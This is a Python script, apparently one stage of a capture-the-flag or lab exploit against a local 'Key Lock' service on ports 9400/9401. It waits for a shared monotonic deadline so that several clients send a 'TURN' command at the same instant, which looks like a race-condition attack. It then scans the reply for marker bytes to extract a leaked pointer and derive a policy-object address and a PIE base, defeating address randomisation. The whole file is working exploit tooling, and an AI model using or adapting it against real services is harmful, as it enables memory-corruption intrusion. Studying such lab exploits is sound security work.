#!/usr/bin/env python3
"""Send TURN to a local Key Lock slot at a shared monotonic deadline."""

import argparse
from pathlib import Path
import re
import socket
import time


def wait_for_deadline(path: Path, offset_ns: int) -> int:
    for _ in range(6000):
        if path.exists():
            break
        time.sleep(0.02)
    else:
        raise TimeoutError(f"deadline file did not appear: {path}")

    deadline = int(path.read_text(encoding="ascii").strip()) + offset_ns
    if deadline <= time.monotonic_ns():
        raise ValueError("deadline is in the past; remove the old file and reschedule")
    while True:
        remaining = deadline - time.monotonic_ns()
        if remaining <= 2_000_000:
            break
        time.sleep((remaining - 2_000_000) / 1_000_000_000)
    while time.monotonic_ns() < deadline:
        pass
    return deadline


def recv_reply(conn: socket.socket, timeout: float = 4.0) -> bytes:
    conn.settimeout(timeout)
    response = bytearray()
    try:
        while True:
            part = conn.recv(65536)
            if not part:
                break
            response.extend(part)
    except socket.timeout:
        pass
    return bytes(response)


def main() -> None:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("port", type=int, choices=(9400, 9401))
    parser.add_argument("label", help="TURN label, e.g. summit or leak")
    parser.add_argument("--deadline-file", type=Path, required=True)
    parser.add_argument("--offset-ns", type=int, default=0)
    parser.add_argument("--leak-size", type=int, choices=(32, 48),
                        help="parse pointer exposed after this many NOTE bytes")
    args = parser.parse_args()
    if "\n" in args.label or "\r" in args.label:
        parser.error("label must not contain a newline")

    with socket.create_connection(("127.0.0.1", args.port), timeout=5) as conn:
        conn.settimeout(5)
        print("BANNER:", repr(conn.recv(4096)), flush=True)
        print(f"ARMED port={args.port} deadline_file={args.deadline_file}",
              flush=True)
        deadline = wait_for_deadline(args.deadline_file, args.offset_ns)
        actual = time.monotonic_ns()
        conn.sendall(f"TURN {args.label}\n".encode())
        print(f"SENT port={args.port} offset_ns={actual - deadline}", flush=True)
        response = recv_reply(conn)

    print("RESPONSE:", repr(response), flush=True)
    if args.leak_size:
        marker = (b"A" if args.leak_size == 32 else b"B") * (args.leak_size - 0x10)
        match = re.search(re.escape(marker) + b"(.{6})", response, re.S)
        if not match:
            print("LEAK: marker not found", flush=True)
            return
        pointer = int.from_bytes(match.group(1) + b"\x00\x00", "little")
        print(f"LEAK_PTR=0x{pointer:x}", flush=True)
        if args.leak_size == 32:
            print(f"H3_POLICY_ADDR=0x{pointer - 0x38:x}", flush=True)
        else:
            print(f"PIE_BASE=0x{pointer - 0x5be0:x}", flush=True)


if __name__ == "__main__":
    main()
